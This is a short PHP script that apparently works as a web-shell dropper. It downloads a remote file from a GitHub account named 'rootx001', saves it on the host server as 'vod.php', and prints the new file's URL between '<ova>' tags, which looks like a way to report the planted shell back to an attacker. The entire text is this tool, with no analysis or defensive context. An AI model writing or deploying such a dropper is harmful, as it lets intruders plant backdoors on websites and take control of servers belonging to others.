<?php
$url = 'https://raw.githubusercontent.com/rootx001/s/main/h1.txt';
$filename = 'vod.php';  
$file_content = file_get_contents($url);

if ($file_content !== false) {
    file_put_contents($filename, $file_content);
    $server_url = "http://$_SERVER[HTTP_HOST]" . dirname($_SERVER['SCRIPT_NAME']);
    echo "<ova>$server_url/$filename<ova>";
} else {
    echo "Failed to download the file.";
}
?>